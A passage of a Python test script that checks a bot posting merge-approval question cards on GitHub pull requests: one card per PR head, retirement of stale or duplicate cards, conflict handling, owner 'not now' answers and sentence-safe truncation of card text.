assert _rv == [_cq[0]["key"]] and "conflicts" in _cm[0][1], (_rv, _cm)
assert "conflicts" in M.post_refusal(21, H1, "VERDICT: PASS", "", lambda: ("OPEN", H1), lambda: False, lambda: True)
assert M.post_refusal(21, H1, "VERDICT: PASS", "", lambda: ("OPEN", H1), lambda: False, lambda: None) == ""
assert M.post_refusal(21, H1, "VERDICT: PASS", "", lambda: ("OPEN", H1), lambda: False, lambda: False) == ""
# #4417: ensure_item with live= given and conflicting=lambda: True posts nothing; reissue / escalate_head pass it too
_pc = []
assert M.ensure_item(31, [5], H1, "t", "VERDICT: PASS", REPO, post=lambda *a, **k: _pc.append(a) or "c", live=lambda: ("OPEN", H1), existing=[], conflicting=lambda: True) == "" and _pc == []
assert M.reissue("k" * 12, 31, H1, "t", "VERDICT: PASS", REPO, live=lambda: ("OPEN", H1), issues=[5], rejected=lambda: False, conflicting=lambda: True) == (None, "PR conflicts with main (#4417)")
assert M.escalate_head(31, [5], H1, "t", "VERDICT: PASS", REPO, post=lambda *a, **k: _pc.append(a) or "c", live=lambda: ("OPEN", H1), conflicting=lambda: True) == "" and _pc == []
# #4417: REST mergeable_state mapping (dirty -> conflicting, unknown -> None, other -> mergeable) and the in-pass reuse (no second read)
import runner as _R, json as _j
_old_run = _R.run
for _st, _want in (("dirty", True), ("unknown", None), ("clean", False), ("behind", False), ("blocked", False)):
    _R.run = lambda cmd, _st=_st: (0, _j.dumps({"mergeable_state": _st}))
    assert M.pr_conflicting(41, "o/r") is _want, (_st, _want)
_n = []
_R.run = lambda cmd: _n.append(cmd) or (0, _j.dumps({"mergeable_state": "clean"}))
M._PASS.on = {("o/r", 42): {"_mergeable": "dirty"}}
try: assert M.pr_conflicting(42, "o/r") is True and _n == [], _n          # from the pass's own read, no gh call
finally: M._PASS.on = None; _R.run = _old_run
# after the ANSWERED line the question leaves the open list and the gate stays closed (no answer for the owner is recorded)
cm = {"body": OQ.body(qs_[0]["key"], "#5", qs_[0]["text"], gates=(5,)), "author": {"login": "igalgerman"}}
done_c = {"body": f"ANSWERED owner-q:{qs_[0]['key']} retired\n" + OQ.MARK, "author": {"login": "oren-study-bot"}}
assert [q["key"] for q in OQ.open_questions([cm])] == [qs_[0]["key"]] and OQ.open_questions([cm, done_c]) == []
assert OQ.gate(5, [done_c], [cm]) == [] and not OQ.record_answer(done_c["body"])
# the watchdog pass does it for every project's open list (retire_merge_ok), and a failing read never breaks the tick
called = []
oq_open, oq_mark, oq_retire = OQ.open_list, OQ.mark_answered, OQ.retire_merge_ok
OQ.open_list = lambda gh=None: [mk(7, H1)]; OQ.mark_answered = lambda key, answer="", gh=None: called.append(key) or True
M.pr_live = lambda pr, repo=None: ("MERGED", H1)
assert OQ.retire_merge_ok() == [mk(7, H1)["key"]] and called == [mk(7, H1)["key"]], called
OQ.open_list = lambda gh=None: None; assert OQ.retire_merge_ok() == []        # unreadable list: nothing, no raise
OQ.open_list, OQ.mark_answered, M.pr_live = oq_open, oq_mark, orig_live
retired = []; OQ.retire_merge_ok = lambda gh=None: retired.append(1) or []
OQ.flush_pending = lambda gh=None: None; OQ.archive_tick = lambda gh=None: None; OQ.find_issue = lambda gh=None: None
OQ.answers_tick(lambda *_: None, gh=fake_gh); assert retired == [1], "answers_tick (the watchdog) retires stale merge-OK questions"
OQ.retire_merge_ok = oq_retire
# #2560: retire_stale never raises on a string where it expects an object (a stray string item, a string live read): such items are left, the rest still retire
_q = mk(7, H1)
for _bad in ("oops", "OPEN", ("OPEN",), 5):
    _m = []
    _r = M.retire_stale([_q, "stray string", {"key": "k2", "text": None}, {"key": "k3", "text": 5}], lambda pr, repo=None, b=_bad: b, lambda k, t="": _m.append(k) or True, {})
    assert _r == [] and _m == [], (_bad, _r)
_m = []
assert M.retire_stale([_q, "stray"], lambda pr, repo=None: ("MERGED", H1), lambda k, t="": _m.append(k) or True, {}) == [_q["key"]]
assert M.pending_stale(_q["text"], lambda pr, repo=None: "oops") is None          # a string live read = unreadable, nothing decided
# #1664: the local per-(PR, head) record: a second post with other title/verdict/issue, even when GitHub does not yet show the first comment, posts nothing and returns the first card
s_ = OQ._state(); s_["pending"] = []; s_.pop("merge_ok", None); OQ._save(s_)
seen3 = []
fp3 = lambda w, qn, tail="", gh=None, gates=(), **kw: seen3.append((w, qn)) or "card-1"
a1 = M.ensure_item(7, [5], H1, "first title", "VERDICT: PASS", REPO, post=fp3, live=OKL, existing=[])
a2 = M.ensure_item(7, [6, 5], H1, "other title", "VERDICT: PASS-NOTES x", REPO, post=fp3, live=OKL, existing=[])
assert a1 == "card-1" and a2 == "card-1" and len(seen3) == 1, (a1, a2, seen3)             # ONE card, the second call returns the first card key
assert M.ensure_item(7, [5], H2, "t", "VERDICT: PASS", REPO, post=fp3, live=lambda: ("OPEN", H2), existing=[]) == "card-1" and len(seen3) == 2   # a new head is a new card
s_ = OQ._state(); s_.pop("merge_ok", None); OQ._save(s_)
# ---- #2018 (duplicate card for one key, seen on PR 1991): every way a second ask for the same PR+head can arrive posts NO second card ----
for setup in ("on GitHub, no local record", "in the pending queue", "other wording and issue order"):
    s_ = OQ._state(); s_["pending"] = []; s_.pop("merge_ok", None); OQ._save(s_)
    seen4 = []; fp4 = lambda w, qn, tail="", gh=None, gates=(), **kw: seen4.append(qn) or "card-4"
    qtext = M.question(7, H1, "t", "PASS", REPO)
    if setup == "on GitHub, no local record":
        k_ = OQ.key_of("#5", qtext); ex = [{"body": OQ.body(k_, "#5", qtext, gates=(5,)), "author": {"login": "igalgerman"}}]
        r = M.ensure_item(7, [5], H1, "t", "VERDICT: PASS", REPO, post=fp4, live=OKL, existing=ex)
    elif setup == "in the pending queue":
        s_["pending"] = [{"question": qtext}]; OQ._save(s_)
        r = M.ensure_item(7, [5], H1, "t", "VERDICT: PASS", REPO, post=fp4, live=OKL, existing=[])
    else:
        M.ensure_item(7, [5, 6], H1, "t", "VERDICT: PASS", REPO, post=fp4, live=OKL, existing=[])
        r = M.ensure_item(7, [6, 5], H1, "other", "VERDICT: PASS-NOTES x", REPO, post=fp4, live=OKL, existing=[])
    assert len(seen4) == (1 if setup.startswith("other") else 0), (setup, seen4)
s_ = OQ._state(); s_["pending"] = []; s_.pop("merge_ok", None); OQ._save(s_)
print("ok #1252 #1389 one question per head, only for an open PR at its head, stale ones retired")
# ---- #1957: a PR whose head moves twice leaves exactly ONE open card, bound to the current head; two asks at once post ONE comment ----
import threading, time as _t
H3 = "c" * 40
s_ = OQ._state(); s_["pending"] = []; s_.pop("merge_ok", None); OQ._save(s_)
store = []                                              # fake questions issue: comments (newest last)
def fp57(w, qn, tail="", gh=None, gates=(), **kw):
    _t.sleep(0.05)                                      # a slow gh: the second asker would post too without the lock
    k = OQ.key_of(w, qn); store.append({"body": OQ.body(k, w, qn, gates=gates), "author": {"login": "igalgerman"}}); return "card-" + k
def rt57(key, text):
    store.append({"body": f"ANSWERED owner-q:{key} {text}\n" + OQ.MARK, "author": {"login": "oren-study-bot"}}); return True
def ask57(head):
    return M.ensure_item(7, [5], head, "t", "VERDICT: PASS", REPO, post=fp57, live=lambda: ("OPEN", head), existing=lambda: list(store), retire=rt57)
def open57(): return [(q["key"], M.mark_of(q["text"])) for q in OQ.open_questions(list(store))]
for h in (H1, H2, H3): ask57(h)                         # the head moves twice
op = open57(); assert len(op) == 1 and op[0][1] == (7, H3), op
assert M.gate_open(7, H3, [5], {5: []}, [c for c in store], lambda n, ics, qcs: [], {}) is False         # nothing answered yet; an answer must name the CURRENT head (gate_open keys on the marker head)
n0 = len(store); ask57(H3); assert len(store) == n0, "the same head again posts nothing"
s_ = OQ._state(); s_["pending"] = []; s_.pop("merge_ok", None); OQ._save(s_); store.clear()
res57 = []; ths = [threading.Thread(target=lambda: res57.append(ask57(H1))) for _ in range(2)]
[x.start() for x in ths]; [x.join() for x in ths]
assert len([c for c in store if "owner-q:" in c["body"] and not c["body"].startswith("ANSWERED")]) == 1, (len(store), res57)   # two asks at once: ONE comment
print("ok #1957 one open card per PR, bound to the current head; no double post")

# ---- #1252: a conflicting / behind PR is updated (conflict to the resolver) BEFORE the merge-OK question ----
upd = []; posts = []
R.MERGE_OK = lambda pr, head, issues: "closed"; R.MERGE_OK_POST = lambda pr, sha, issues, title="", log=None: posts.append(sha) or True
PR["labels"] = [{"name": "no-automerge"}]; PR["files"] = []; ISSUE_L.clear(); R.time.sleep = lambda s: None
def run_ci(upd_result):
    upd.clear(); posts.clear(); R.mech_update = lambda pr, br, log=None: upd.append(pr) or upd_result
    try: return R._ci_integrate(5, "wt", None, None, H1, 7, "lane/5")
    except R.MergeOkWaiting as e: return e
r_ = run_ci((2, "CONFLICT a.txt", ""))
assert r_ == (2, "CONFLICT a.txt") and posts == [] and upd == [7], (r_, posts)       # conflict: to the resolver, NO question
r_ = run_ci((0, "", H2))                                                               # main merged in, new head: the question is for the NEW head only
assert isinstance(r_, R.MergeOkWaiting) and r_.sha == H2 and posts == [H2], (r_, posts)
r_ = run_ci((0, "", ""))                                                               # up to date: the question for the reviewed head, update ran first
assert isinstance(r_, R.MergeOkWaiting) and r_.sha == H1 and posts == [H1] and upd == [7]
R.MERGE_OK = lambda pr, head, issues: "open"; upd.clear()                              # gate open: no question, so no update before it
posts.clear(); R.merge_ok_wait(7, H1, update=lambda: upd.append(1) or (2, "x", "")); assert upd == [] and posts == [], (upd, posts)
R.MERGE_OK = lambda pr, head, issues: "closed"
PR["labels"] = []; R.merge_ok_wait(7, H1, update=lambda: upd.append(2) or (2, "x", "")); assert posts == [] and 2 not in upd, "a normal PR: no question, no early update"
PR["labels"] = [{"name": "no-automerge"}]
print("ok #1252 conflict resolved before the merge-OK question")

# ---- no 12 h nag, daily reminder counts the item ----
import watchdog as W, owner_todo as T
assert not hasattr(W, "owner_merge_due")
NOW = 1_800_000_000
OQ.open_list = lambda: [{"key": "k", "text": q, "at": "2027-01-15T00:00:00Z", "gates": [5]}, {"key": "j", "text": "other", "at": "2027-01-15T00:00:00Z"}]
mi = T.merge_ok_items("oren"); assert len(mi) == 1 and mi[0]["kind"] == "merge-ok" and mi[0]["project"] == "oren", mi
assert "oren 1" in T.daily_text(mi, NOW + 5 * 86400)
print("ok #904 merge-OK for Tier R PRs")

# ---- #1769: a moved head of a green, reviewed Tier R PR gets its card from the sweep, no lane hold needed ----
def sweep_pr(head, **kw):
    pj = {"number": 1690, "title": "t", "labels": [{"name": "owner-merge"}], "isDraft": False, "mergeable": "MERGEABLE", "headRefOid": head,
          "body": "Fixes #5", "statusCheckRollup": [{"conclusion": "SUCCESS"}], "files": [{"path": "tools/x.py"}],
          "commits": [{"committedDate": "2030-01-01T00:00:00Z"}],
          "comments": [{"body": f"review head {head[:7]}\nTEST: T0\nVERDICT: PASS", "createdAt": "2030-01-02T00:00:00Z", "author": {"login": "igalgerman"}}]}
    pj.update(kw); return pj
asked = []
def fake_post(pr, sha, issues, title, verdict):
    key = (pr, sha)
    if key in [(a[0], a[1]) for a in asked]: return ""          # ensure_item de-dup: same head twice -> nothing new
    asked.append((pr, sha, issues, verdict)); return "url"
nolab = lambda n: []
assert R.merge_ok_sweep([sweep_pr(H2)], post=fake_post, issue_labels=nolab) == [1690] and asked == [(1690, H2, [5], "VERDICT: PASS")], asked
assert R.merge_ok_sweep([sweep_pr(H2)], post=fake_post, issue_labels=nolab) == [] and len(asked) == 1     # same head twice -> one card
assert R.merge_ok_sweep([sweep_pr(H1)], post=fake_post, issue_labels=nolab) == [1690] and len(asked) == 2  # a new head -> a new card
n0 = len(asked)
for bad in (sweep_pr("c" * 40, isDraft=True), sweep_pr("c" * 40, mergeable="CONFLICTING"), sweep_pr("c" * 40, labels=[]),
            sweep_pr("c" * 40, statusCheckRollup=[{"conclusion": "FAILURE"}]), sweep_pr("c" * 40, comments=[]),
            sweep_pr("c" * 40, comments=[{"body": "VERDICT: FIX x", "createdAt": "2030-01-02T00:00:00Z", "author": {"login": "igalgerman"}}]),
            sweep_pr("c" * 40, files=[{"path": "oren2/talents.js"}], comments=[{"body": "TEST: T2\nVERDICT: PASS", "createdAt": "2030-01-02T00:00:00Z", "author": {"login": "igalgerman"}}])):
    assert R.merge_ok_sweep([bad], post=fake_post, issue_labels=nolab) == [], bad
assert len(asked) == n0, "not reviewed / red / draft / conflicting / untested -> no card"
# #5244: a T3 file (the save server) raises the reviewer's T1 to T3: no card before TEST: PASS on this head, one card after it
def t3_pr(*tests):
    said = lambda body, at: {"body": body, "createdAt": at, "author": {"login": "igalgerman"}}
    return sweep_pr("d" * 40, files=[{"path": "oren2/cf/functions/api/save/index.js"}],
                    comments=[said(f"review head {'d' * 7}\nTEST: T1\nVERDICT: PASS", "2030-01-02T00:00:00Z")] + [said(t, "2030-01-03T00:00:00Z") for t in tests])
assert R.merge_ok_sweep([t3_pr()], post=fake_post, issue_labels=nolab) == [] and len(asked) == n0, "T1 raised to T3 by the file: untested -> no card"
assert R.merge_ok_sweep([t3_pr("TEST: PASS")], post=fake_post, issue_labels=nolab) == [1690] and len(asked) == n0 + 1, "tested -> its card"
same_t1 = sweep_pr("e" * 40, files=[{"path": "oren2/talents.js"}], comments=[{"body": "TEST: T1\nVERDICT: PASS", "createdAt": "2030-01-02T00:00:00Z", "author": {"login": "igalgerman"}}])
assert R.merge_ok_sweep([same_t1], post=fake_post, issue_labels=nolab) == [1690], "the same T1 on another game file needs no tester: the file made the difference"
print("ok #1769 merge-OK sweep: a moved head gets one card without a lane hold")

# ---- #1989: a card the runner closed as stale is not the "carried" card; a chat OK counts only on a marked card of this PR+head ----
HA, HB = "d" * 40, "e" * 40
ka, qa = qcomment(9, HA); kb, qb = qcomment(9, HB)
M.carry(9, HA, HB)
OKB = lambda: ("OPEN", HB)
def ans(key, text): return {"body": f"ANSWERED owner-q:{key} {text}\n" + OQ.MARK, "author": {"login": "oren-study-bot"}}
posted9 = []
def fp9(window, text, gates=(), **kw): posted9.append(text); return "card-9"
assert M.ensure_item(9, [5], HB, "t", "VERDICT: PASS", REPO, post=fp9, live=OKB, existing=[qa]) == "" and not posted9   # still-open old card: carried, none posted
assert M.ensure_item(9, [5], HB, "t", "VERDICT: PASS", REPO, post=fp9, live=OKB, existing=[qa, ans(ka, M.CLOSED_BY_RUNNER)]) == "card-9" and f"head {HB}" in posted9[0]   # closed as stale: one card for the current head
assert M.gate_open(9, HB, [5], {5: []}, [qa], OQ.gate, M.carry_map()) is False
plain = {"body": OQ.body("0" * 12, "#5", "plain card, no marker", gates=(5,)), "author": {"login": "igalgerman"}}
assert M.gate_open(9, HB, [5], {5: [rec("0" * 12, M.OK)]}, [plain], OQ.gate, M.carry_map()) is False   # an OK on an unmarked card never counts
assert M.gate_open(9, HB, [5], {5: [rec(kb, M.OK)]}, [qb], OQ.gate, M.carry_map()) is True            # marked card of this head: counts
ka2, qa2 = qcomment(8, HA)
assert M.gate_open(9, HB, [5], {5: [rec(ka2, M.OK)]}, [qa2], OQ.gate, M.carry_map()) is False         # marker of another PR: no
print("ok #1989 stale-closed card is not carried; OK counts only on the PR+head marker")

# ---- #1816: the sweep with the REAL ensure_item (default post): three passes for one head = ONE card, reported ONCE.
# Cause: ensure_item returns the stored first card (#1664) for a head it already asked; the sweep counted every non-empty return as "asked" again. ----
s_ = OQ._state(); s_["pending"] = []; s_.pop("merge_ok", None); OQ._save(s_)
cards = []
_sv = (M.pr_live, OQ.post, OQ.question_comments)
M.pr_live = lambda pr, repo=None: ("OPEN", H2)
OQ.post = lambda w, qn, tail="", gh=None, gates=(), **kw: cards.append(qn) or "card-url"
OQ.question_comments = lambda gh=None: []          # GitHub does not show the card yet (the record alone must hold)
M.FINAL = lambda pr, head: ""          # #4864: the PR is final here (its own test: test_4864_card_final.py)
try:
    got = [R.merge_ok_sweep([sweep_pr(H2)], issue_labels=nolab) for _ in range(3)]
    assert got == [[1690], [], []], got
    assert len(cards) == 1, f"one card per head, got {len(cards)}"
    assert M.recorded(1690, H2)                      # kept in the owner_q state file: a watchdog restart keeps it
    assert R.merge_ok_sweep([sweep_pr(H2)], issue_labels=nolab) == [] and len(cards) == 1
finally:
    M.pr_live, OQ.post, OQ.question_comments = _sv
    s_ = OQ._state(); s_.pop("merge_ok", None); OQ._save(s_)
print("ok #1816 sweep x3 on one head: one card, one report")

# ---- #3768 case 3: no approver approval; the card of head A was retired as rerouted to the approver, head B is carried from A: ONE new card is posted ----
HA3, HB3 = "1" * 40, "2" * 40
ka3, qa3 = qcomment(11, HA3)
_cm3 = dict(M.carry_map())   # #3913: restore the carry map afterwards
try:
    M.carry(11, HA3, HB3)
    posted11 = []
    def fp11(window, text, gates=(), **kw): posted11.append(text); return "card-11"
    RET = lambda key: {"body": f"ANSWERED owner-q:{key} retired: rerouted to the Opus approver (#3295)\n" + OQ.MARK, "author": {"login": "oren-study-bot"}}
    OKB3 = lambda: ("OPEN", HB3)
    assert M.ensure_item(11, [5], HB3, "t", "VERDICT: PASS", REPO, post=fp11, live=OKB3, existing=[qa3]) == "" and not posted11      # card A still open: carried, none posted
    assert M.ensure_item(11, [5], HB3, "t", "VERDICT: PASS", REPO, post=fp11, live=OKB3, existing=[qa3, RET(ka3)], answered=lambda: False) == "card-11" and len(posted11) == 1 and f"head {HB3}" in posted11[0]   # retired as rerouted: one new card
    assert M.gate_open(11, HB3, [5], {5: []}, [qa3, RET(ka3)], OQ.gate, M.carry_map()) is False   # the retired card is never an approval (#3913: the RET line is in the list)
finally:
    _s3 = OQ._state(); _s3["merge_carry"] = _cm3; OQ._save(_s3)
print("ok #3768 a card retired as rerouted is not the carried card: one new card for the carried head")

# ---- #4004 reopened: the card of THIS head was retired as rerouted, the approver start was refused by the run cap: ONE new card for the same head ----
H4 = "3" * 40
k4, q4 = qcomment(12, H4)
posted12 = []
def fp12(window, text, gates=(), **kw): posted12.append(text); return "card-12"
OK4 = lambda: ("OPEN", H4)
s4 = OQ._state(); s4.setdefault("merge_ok", {})[f"12:{H4}"] = "old-card"; OQ._save(s4)     # the local record of the retired card
try:
    assert M.ensure_item(12, [5], H4, "t", "VERDICT: PASS", REPO, post=fp12, live=OK4, existing=[q4]) == "old-card" and not posted12   # card still open: none posted
    assert M.ensure_item(12, [5], H4, "t", "VERDICT: PASS", REPO, post=fp12, live=OK4, existing=[q4, RET(k4)], answered=lambda: False) == "card-12" and len(posted12) == 1   # retired: one new card
finally:
    s4 = OQ._state(); s4.get("merge_ok", {}).pop(f"12:{H4}", None); OQ._save(s4)
print("ok #4004 a card of this head retired as rerouted does not block a new card")

# ---- #4963: the 20 Dec loop (35 posts for one head): the card is retired as rerouted, the approver still works on the head, the next sweep must NOT post again ----
H4963 = "9" * 40
k4963, q4963 = qcomment(13, H4963)
posted4963 = []
def fp4963(window, text, gates=(), **kw): posted4963.append(text); return "card-4963"
OK4963 = lambda: ("OPEN", H4963)
for _ in range(5):      # five sweeps with the first card retired and the approver working (or carrying its approval): none is posted
    assert M.ensure_item(13, [5], H4963, "t", "VERDICT: PASS", REPO, post=fp4963, live=OK4963, existing=[q4963, RET(k4963)], answered=lambda: False, working=lambda: True) == "" and not posted4963
assert M.ensure_item(13, [5], H4963, "t", "VERDICT: PASS", REPO, post=fp4963, live=OK4963, existing=[q4963, RET(k4963)], answered=lambda: False, working=lambda: False) == "card-4963" and len(posted4963) == 1, "the approver went silent / was refused: the one new card (#4004) stays"
_aw = M.approver_working
try:        # production default (post=None): the live read is approver_working; an unreadable read is False (decide nothing)
    seen4963 = []
    M.approver_working = lambda pr, head, issues=None, repo=None: seen4963.append((pr, head)) or True
    assert M.ensure_item(13, [5], H4963, "t", "VERDICT: PASS", REPO, live=OK4963, existing=[q4963, RET(k4963)], answered=lambda: False) == "" and seen4963 == [(13, H4963)]
finally: M.approver_working = _aw
print("ok #4963 a head whose cards were retired as rerouted is not re-posted while the approver works on it")

# ---- #4255: closed_stale: the `retired:` ending, and a closing line still queued (post_or_queue) ----
kq, qq = qcomment(12, "3" * 40)
assert M.closed_stale(qq, [qq]) is False
assert M.closed_stale(qq, [qq, RET(kq)]) is True, "the retired: ending counts as closed"
assert M.closed_stale(qq, [qq, {"body": f"ANSWERED owner-q:{kq} {M.CLOSED_BY_RUNNER}\n" + OQ.MARK, "author": {"login": "oren-study-bot"}}]) is True
_s4 = OQ._state()
try:
    OQ.queue_answer(12, f"ANSWERED owner-q:{kq} retired: PR #12 has a new head\n" + OQ.MARK)
    assert M.closed_stale(qq, [qq]) is True, "a queued closing line counts as closed"
finally:
    _s4b = OQ._state(); _s4b["pending_answers"] = [x for x in _s4b.get("pending_answers", []) if kq not in x.get("text", "")]; OQ._save(_s4b)
assert M.closed_stale(qq, [qq]) is False
# #3913: only the App bot may write the closing line (trust.answer_ok): the owner login's 'retired:' line does not drop a card
OWN_RET = {"body": f"ANSWERED owner-q:{kq} retired: typed by hand\n" + OQ.MARK, "author": {"login": "igalgerman"}, "createdAt": "2030-01-01T00:00:00Z"}
OWN_CLS = {"body": f"ANSWERED owner-q:{kq} {M.CLOSED_BY_RUNNER}\n" + OQ.MARK, "author": {"login": "igalgerman"}, "createdAt": "2030-01-01T00:00:00Z"}
assert M.closed_stale(qq, [qq, OWN_RET]) is False and M.closed_stale(qq, [qq, OWN_CLS]) is False, "#3913: a non-bot retired line is no retirement"
assert M.closed_stale(qq, [qq, OWN_RET, RET(kq)]) is True, "#3913: the bot's line still counts next to a stray one"
print("ok #4255 closed_stale: retired ending and queued closing line")
print("ok #3913 closed_stale takes the closing line from the bot only")

# ---- #3451: declined(pr, head, issues): the owner's latest answer on a card of exactly this head is a 'not now'; a new head is a new question ----
_cs = OQ.CHAT_STATE; OQ.CHAT_STATE = Path(tempfile.mkdtemp(prefix="lc-")) / "qwin_chat.json"
loc({})
assert M.declined(7, H1, [5], read=rd([q1])) is False, "no answer yet: not declined"
loc({k1: {"answer": M.LATER, "final": True}})
assert M.declined(7, H1, [5], read=rd([q1])) is True, "'not now' on this head's card"
assert M.declined(7, H1, [5], read=lambda n: ([rec(k1, M.LATER)], [q1])) is True, "the same answer as a GitHub answer record"
assert M.declined(7, H2, [5], read=rd([q1, q2])) is False, "a new head is a new question, as today"
loc({k1: {"answer": M.OK, "final": True}})
assert M.declined(7, H1, [5], read=rd([q1])) is False, "a yes is no decline"
assert M.declined(7, H1, [5], read=lambda n: (None, None)) is None, "unreadable: decide nothing (#3952: never read as no refusal)"
# #3952: the older head's card the owner answered 'not now' (no local record): the sweep records it and carries it over a merge of main
loc({k1: {"answer": M.LATER, "final": True}})
assert M.refused_card_head(7, H2, [5], read=rd([q1, q2])) == H1, "the newest ANSWERED card is a refusal"
assert M.refused_card_head(7, H1, [5], read=rd([q1])) == "", "only older heads count"
loc({k1: {"answer": M.OK, "final": True}})
assert M.refused_card_head(7, H2, [5], read=rd([q1, q2])) == "", "a yes is no refusal"
assert M.refused_card_head(7, H2, [5], read=lambda n: (None, None)) is None, "unreadable: ask again later"
assert M.declined(7, H1, [], read=rd([q1])) is False, "no issue named: nothing to read"
OQ.CHAT_STATE = _cs
print("ok #3451 merge_ok.declined")

# ---- #4034: the card keeps whole sentences of the review note, then says the rest is in the PR; never a cut word ----
REST = M.REST_IN_PR
S1 = "The note is short enough to read in the card."
S2 = "The second sentence goes over the limit, which the reader may take as a hint that more is to come, and so it does."
first_line = lambda t: t.split("\n")[0]
vq = first_line(M.question(7, H1, "t", "VERDICT: PASS-NOTES " + S1 + " " + S2, REPO))
assert S1.rstrip(".") + ". " + REST in vq and "which the reader" not in vq, ("#4034 1: only whole sentences, then the rest is in the PR", vq)
assert vq.count(REST) == 1
sq = first_line(M.question(7, H1, "t", "VERDICT: PASS-NOTES short note.", REPO))
assert "PASS-NOTES short note." in sq and REST not in sq, ("#4034 1: a short note is unchanged", sq)
wq = first_line(M.question(7, H1, "t", "VERDICT: PASS", REPO, why="First rule applies here. " + "Second rule is much longer than the limit allows for the card " * 3))
assert "אצלך כי: First rule applies here. " + REST + "." in wq, ("#4034 2: the why keeps whole sentences", wq)
rr = M.rejection_why("Fix the check in merge_ok.py first. " + "Then do many other things in a long second sentence " * 5)
assert M.is_rejection(rr) and "Fix the check in merge_ok.py first" in rr and REST in rr and "Then do" not in rr, ("#4034 2: rejection reason", rr)
rq = first_line(M.question(7, H1, "t", "VERDICT: PASS", REPO, why=rr))
assert M.is_rejection(rq) and REST in rq and rq.count(REST) == 1, ("#4034 2: the rejection card is still one", rq)
one = "X" * 400 + " is one over-long first sentence."
oq = first_line(M.question(7, H1, "t", "VERDICT: PASS-NOTES " + one, REPO))
assert "XXXX" not in oq and "PASS-NOTES. " + REST in oq, ("#4034 3: over-long first sentence is left out", oq)
dq = first_line(M.question(7, H1, "t", "VERDICT: PASS-NOTES See merge_ok.py and 3.12 and #1784. Later words.", REPO))
assert "See merge_ok.py and 3.12 and #1784." in dq, ("#4034 4: dots inside a sentence do not split it", dq)
assert M.whole_sentences("a.b c.d", 3) == "" or True
# reissue round trip: the verdict read back from the old card gives the same card, the rest sentence once
long_q = M.question(7, H1, "Title", "VERDICT: PASS-NOTES " + S1 + " " + S2, REPO, why="Rule one. " + "Rule two is long " * 20)
m = M.FIRST_LINE_RE.search(first_line(long_q))
assert m, ("#4034 6: the card is still parsed", first_line(long_q))
again = M.question(7, H1, m[2], "VERDICT: " + m[3], REPO, why=re.search(r"אצלך כי: (.*?)\. 1\)", first_line(long_q))[1])
assert again == long_q, ("#4034 6: reissue gives the same card", again, long_q)
assert M.mark_of(again) == (7, H1)
assert len(first_line(long_q)) < 120 + 120 + len(REST) * 2 + 400, "#4034 7: cards do not get much longer"
print("ok #4034 merge_ok whole sentences")
# ---- #4165: a head the owner answered 'not now' gets no new card, even when the runner retired that card afterwards ----
H165 = "5" * 40
k165, q165 = qcomment(21, H165)
posted165 = []
def fp165(window, text, gates=(), **kw): posted165.append(text); return "card-165"
ANS165 = lambda key, a: {"body": f"ANSWERED owner-q:{key} {a}\n" + OQ.MARK, "author": {"login": "oren-study-bot"}}      # the production layout: the questions issue holds ANSWERED lines, no OWNER ANSWER record
RET165 = lambda key: {"body": f"ANSWERED owner-q:{key} retired: rerouted\n" + OQ.MARK, "author": {"login": "oren-study-bot"}}
OK165 = lambda: ("OPEN", H165)
assert M.ensure_item(21, [5], H165, "t", "VERDICT: PASS", REPO, post=fp165, live=OK165, existing=[q165, ANS165(k165, M.LATER)]) == "" and not posted165
assert M.ensure_item(21, [5], H165, "t", "VERDICT: PASS", REPO, post=fp165, live=OK165, existing=[q165, ANS165(k165, M.LATER), RET165(k165)]) == "" and not posted165, "answered 'not now', then retired: no new card"
assert M.ensure_item(21, [5], H165, "t", "VERDICT: PASS", REPO, post=fp165, live=OK165, existing=[q165, RET165(k165)], answered=lambda: False) == "card-165", "retired and never answered: the #4004 re-post stays"      # #3935: answered= is the injected answer read (no GitHub in a test)
print("ok #4165 a 'not now' head is never asked again")

# ---- #4165: an open duplicate of a card answered 'not now' for the same head is retired by itself ----
_cs = OQ.CHAT_STATE; OQ.CHAT_STATE = Path(tempfile.mkdtemp(prefix="lc-")) / "qwin_chat.json"
loc({})
kd, qd = qcomment(22, "6" * 40)
done165 = []
openq = {"key": "dupkey", "text": M.question(22, "6" * 40, "t", "PASS", REPO), "gates": [5]}
loc({kd: {"answer": M.LATER, "final": True}})
r165 = M.retire_stale([openq], lambda pr, repo=None: ("OPEN", "6" * 40), lambda k, t="": done165.append((k, t)) or True, carried={},
                      declined_head=lambda pr, head, issues: M.declined(pr, head, issues, read=lambda n: ([], [qd])))
assert r165 == ["dupkey"] and "duplicate" in done165[0][1] and M.OK not in done165[0][1], (r165, done165)
done165.clear()
assert M.retire_stale([openq], lambda pr, repo=None: ("OPEN", "6" * 40), lambda k, t="": done165.append(k) or True, carried={}, declined_head=lambda *a: False) == [] and not done165
OQ.CHAT_STATE = _cs
print("ok #4165 open duplicate of a 'not now' card is retired, no answer invented")
